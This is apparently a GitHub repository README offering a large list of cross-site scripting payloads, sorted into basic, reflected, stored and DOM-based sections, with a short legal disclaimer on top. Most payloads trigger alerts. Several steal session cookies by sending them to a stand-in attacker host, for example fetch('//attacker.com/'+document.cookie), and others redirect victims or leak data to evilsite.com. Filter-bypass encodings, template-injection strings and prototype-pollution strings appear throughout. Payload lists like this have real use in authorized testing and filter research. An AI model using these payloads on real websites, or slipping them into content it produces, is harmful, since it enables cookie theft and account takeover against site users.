# XSS-Educational-Payloads
## ⚠️ Legal & Educational Disclaimer

**For Educational and Research Purposes Only.**

This repository contains Cross-Site Scripting (XSS) payloads designed strictly for educational purposes, defensive security research, and skill development for beginners. 

* **Prohibited Use:** The unauthorized use of these payloads against targets without explicit, prior written consent is strictly prohibited and illegal. 
* **User Responsibility:** By downloading, viewing, or utilizing any material in this repository, you agree that you are entirely responsible for your own actions. 
* **No Liability:** The author(s) and contributors assume absolutely no liability and are not responsible for any misuse, damage, or illegal activity caused by the information provided here.

Always practice security testing inside authorized environments, such as local labs or official bug bounty programs.




📁 Basic XSS Payloads (HTML Body Injection)
These work when the input lands directly inside the HTML body without any encoding/escaping.

text

<script>alert(1)</script>
<script>alert("XSS")</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'"><script>alert(1)</script>
"><img src=x onerror=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<script>confirm(1)</script>
<script>prompt(1)</script>
<script>document.cookie</script>
<script>location="//attacker.com"</script>
<script>fetch("//attacker.com/"+document.cookie)</script>
<img src=x onerror=fetch("//attacker.com/")>
"><svg><script>alert(1)</script>
<svg onbegin=alert(1)>
<svg onend=alert(1)>
<svg onrepeat=alert(1)>
<body onpageshow=alert(1)>
<body onhashchange=alert(1)>
<body onmessage=alert(1)>
<body onwheel=alert(1)>
<body oncopy=alert(1)>
<body oncut=alert(1)>
<body onpaste=alert(1)>
<body ondragstart=alert(1)>
<body ondrop=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<keygen autofocus onfocus=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x>
<svg><animateTransform onbegin=alert(1) attributeName=transform>
<svg><discard onbegin=alert(1)>
<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="alert(1)"></xss>
<style>@keyframes x{}</style><xss style="animation-name:x" onwebkitAnimationStart="alert(1)"></xss>
<listing><img src=1 onerror=alert(1)></listing>
<xmp><img src=1 onerror=alert(1)></xmp>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<svg><p><style><img src=x onerror=alert(1)></style></p></svg>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>
<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src=x onerror=alert(1)></body></foreignObject></svg>
<embed src=javascript:alert(1)>
<object data=javascript:alert(1)>
<isindex type=image src=1 onerror=alert(1)>
<table background=javascript:alert(1)>
<div style=background-image:url(javascript:alert(1))>
<math><mi><mtext><mo><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml>
<body onbeforeprint=alert(1)>
<body onafterprint=alert(1)>
<body onresize=alert(1)>
<body onstorage=alert(1)>
<body onoffline=alert(1)>
<body ononline=alert(1)>
<video poster=javascript:alert(1)>
<track oncuechange=alert(1)>
<form><input name="x" value=""><input name="x" value="javascript:alert(1)">
<select><option value=""><script>alert(1)</script></option></select>
%3Cscript%3Ealert(1)%3C%2Fscript%3E
%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
&#60;script&#62;alert(1)&#60;/script&#62;
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
&#60;svg onload=alert(1)&#62;
<scri%00pt>alert(1)</script>
<svg%00 onload=alert(1)>
<ScRiPt>alert(1)</ScRiPt>
<ImG sRc=x OnErRoR=alert(1)>
"'><script>alert(1)</script>
"'><img src=x onerror=alert(1)>
<a href="javascript:alert(1)">click</a>
<button formaction=javascript:alert(1)>click</button>
<isindex formaction=javascript:alert(1) type=submit>


📁 Reflected XSS Payloads (Context Breakout)
These break out of attribute values, JavaScript strings, or URL contexts.

text

";alert(1)//
';alert(1)//
</script><script>alert(1)</script>
\x3cscript\x3ealert(1)\x3c/script\x3e
`-alert(1)-`
${alert(1)}
";alert(1);"
";setTimeout("alert(1)",0);"
'-prompt(1)-'
\\";alert(1);//
\";alert(1);//
//
alert(1);//
-->alert(1)<!--
" onmouseover=alert(1)
' onfocus=alert(1) autofocus
" autofocus onfocus=alert(1)
" onfocusin=alert(1)
" onfocusout=alert(1)
" onload=alert(1)
" onerror=alert(1)
" onscroll=alert(1)
" onresize=alert(1)
" onselect=alert(1)
" ontoggle=alert(1)
" ontransitionend=alert(1)
" onanimationend=alert(1)
" onwebkittransitionend=alert(1)
" onpointerenter=alert(1)
" onpointerdown=alert(1)
" onpointerup=alert(1)
%0aonpointerenter=%0d=alert(1)
%0donpointerenter=%0a=alert(1)
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
vbscript:msgbox(1)
javascript%3Aalert(1)
//google.com/search?q=<script>alert(1)</script>
'-alert(1)-'
`-alert(1)-`
${alert(1)}
'"><script>alert(1)</script>
"><svg onload=alert(1)>
" autofocus onfocus=alert(1)
" onfocusin=alert(1)
" onfocusout=alert(1)
" onload=alert(1)
" onerror=alert(1)
" onscroll=alert(1)
" onresize=alert(1)
" onselect=alert(1)
" ontoggle=alert(1)
" ontransitionend=alert(1)
" onanimationend=alert(1)
" onwebkittransitionend=alert(1)
" onpointerenter=alert(1)
" onpointerdown=alert(1)
" onpointerup=alert(1)
%0a%0dalert(1)
%0d%0aalert(1)
\r\nalert(1)
\n\ralert(1)
</title><script>alert(1)</script>
</textarea><script>alert(1)</script>
</style><script>alert(1)</script>
</noscript><script>alert(1)</script>
</xmp><script>alert(1)</script>
</listing><script>alert(1)</script>
';alert(1);'
"-alert(1)-"
`-alert(1)-`
\\x3cscript\\x3ealert(1)\\x3c/script\\x3e
\\";alert(1);//
\'-alert(1)-'
" onbeforeprint=alert(1)
" onafterprint=alert(1)
" onresize=alert(1)
" onstorage=alert(1)
" onoffline=alert(1)
" ononline=alert(1)
" onpageshow=alert(1)
" onpagehide=alert(1)


📁 Stored XSS Payloads (Persistence-Ready)
These are designed to be stored in databases, comments, profiles, etc., and executed later.

text

<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'"><script>alert(1)</script>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<script>fetch("//attacker.com/"+document.cookie)</script>
<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="alert(1)"></xss>
<style>@keyframes x{}</style><xss style="animation-name:x" onwebkitAnimationStart="alert(1)"></xss>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x>
<svg><animateTransform onbegin=alert(1) attributeName=transform>
<svg><discard onbegin=alert(1)>
<listing><img src=1 onerror=alert(1)></listing>
<xmp><img src=1 onerror=alert(1)></xmp>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<svg><p><style><img src=x onerror=alert(1)></style></p></svg>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>
<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src=x onerror=alert(1)></body></foreignObject></svg>
<embed src=javascript:alert(1)>
<object data=javascript:alert(1)>
<isindex type=image src=1 onerror=alert(1)>
<table background=javascript:alert(1)>
<div style=background-image:url(javascript:alert(1))>
<math><mi><mtext><mo><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml>
<body onbeforeprint=alert(1)>
<body onafterprint=alert(1)>
<body onresize=alert(1)>
<body onstorage=alert(1)>
<body onoffline=alert(1)>
<body ononline=alert(1)>
<video poster=javascript:alert(1)>
<track oncuechange=alert(1)>
<form><input name="x" value=""><input name="x" value="javascript:alert(1)">
<select><option value=""><script>alert(1)</script></option></select>
%3Cscript%3Ealert(1)%3C%2Fscript%3E
%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
&#60;script&#62;alert(1)&#60;/script&#62;
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
&#60;svg onload=alert(1)&#62;
<scri%00pt>alert(1)</script>
<svg%00 onload=alert(1)>
<ScRiPt>alert(1)</ScRiPt>
<ImG sRc=x OnErRoR=alert(1)>
"'><script>alert(1)</script>
"'><img src=x onerror=alert(1)>
<a href="javascript:alert(1)">click</a>
<button formaction=javascript:alert(1)>click</button>
<isindex formaction=javascript:alert(1) type=submit>
<style>body{background:url('javascript:alert(1)')}</style>
<link rel=stylesheet href=javascript:alert(1)>
<img src="https://evilsite.com/?
<a href="https://evilsite.com/?
{{constructor.constructor("alert(1)")()}}
{{$on.constructor("alert(1)")()}}
{{__proto__["constructor"]["constructor"]("alert(1)")()}}
{{toString().constructor.constructor("alert(1)")()}}
__proto__[test]=alert(1)
constructor.prototype.test=alert(1)
{"__proto__": {"test": "alert(1)"}}
<svg><a><circle><animate attributeName=href values=javascript:alert(1) />
<img id="x" name="y"><script>window.x.y.ownerDocument.defaultView.alert(1)</script>
<form id="x" name="y"><input name="z" value="javascript:alert(1)"></form><script>location=document.x.y.z.value</script>


📁 DOM‑Based XSS Payloads (Client‑Side Execution)
These exploit client‑side JavaScript without server reflection.

text

javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
vbscript:msgbox(1)
javascript%3Aalert(1)
<a href="javascript:alert(1)">click</a>
<button formaction=javascript:alert(1)>click</button>
<isindex formaction=javascript:alert(1) type=submit>
<embed src=javascript:alert(1)>
<object data=javascript:alert(1)>
<video poster=javascript:alert(1)>
<style>body{background:url('javascript:alert(1)')}</style>
<link rel=stylesheet href=javascript:alert(1)>
<img id="x" name="y"><script>window.x.y.ownerDocument.defaultView.alert(1)</script>
<form id="x" name="y"><input name="z" value="javascript:alert(1)"></form><script>location=document.x.y.z.value</script>
{{constructor.constructor("alert(1)")()}}
{{$on.constructor("alert(1)")()}}
{{__proto__["constructor"]["constructor"]("alert(1)")()}}
{{toString().constructor.constructor("alert(1)")()}}
__proto__[test]=alert(1)
constructor.prototype.test=alert(1)
{"__proto__": {"test": "alert(1)"}}
<svg><a><circle><animate attributeName=href values=javascript:alert(1) />
<math><mi><mtext><mo><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml>
javascript:fetch("//attacker.com/"+document.cookie)
javascript:document.body.innerHTML="<img src=x onerror=alert(1)>"
javascript:document.write("<script>alert(1)</script>")
javascript:eval("alert(1)")
javascript:setTimeout("alert(1)")
javascript:setInterval("alert(1)")
javascript:top.location="javascript:alert(1)"
javascript:parent.location="javascript:alert(1)"
javascript:window.open("javascript:alert(1)")
javascript:location.href="javascript:alert(1)"
javascript:location.replace("javascript:alert(1)")
javascript:location.assign("javascript:alert(1)")
javascript:history.pushState(0,0,"javascript:alert(1)")
javascript:document.URL="javascript:alert(1)"
javascript:document.documentURI="javascript:alert(1)"
javascript:document.baseURI="javascript:alert(1)"
javascript:document.cookie="xss=1; path=/;"
javascript:import("data:text/javascript,alert(1)")
javascript:fetch("data:text/html,<script>alert(1)</script>").then(r=>r.text()).then(eval)
javascript:new Function("alert(1)")()
javascript:Reflect.construct(Function,["alert(1)"])()
javascript:Proxy.revocable(Function,{})();(function(){}).constructor("alert(1)")()
javascript:[].constructor.constructor("alert(1)")()
javascript:{}.constructor.constructor("alert(1)")()
javascript:alert`1`
javascript:alert.call(null,1)
javascript:alert.apply(null,[1])
javascript:alert.bind(null)(1)
javascript:confirm`1`
javascript:prompt`1`
<iframe src="javascript:alert(1)">
<frame src="javascript:alert(1)">
<applet code="javascript:alert(1)">
<base href="javascript:alert(1)">
<meta http-equiv="refresh" content="0;url=javascript:alert(1)">
<isindex action="javascript:alert(1)" type=submit>
<form action="javascript:alert(1)" method="post">
<input type="image" src="javascript:alert(1)">
<area href="javascript:alert(1)">
<link href="javascript:alert(1)" rel="stylesheet">
<script src="data:text/javascript,alert(1)"></script>
<object data="data:text/html,<script>alert(1)</script>">
<svg><script xlink:href="data:text/javascript,alert(1)" />
<svg><use href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'></svg>" />
<math><ms><![CDATA[<script>alert(1)</script>]]></ms>
<xul><script>alert(1)</script></xul>
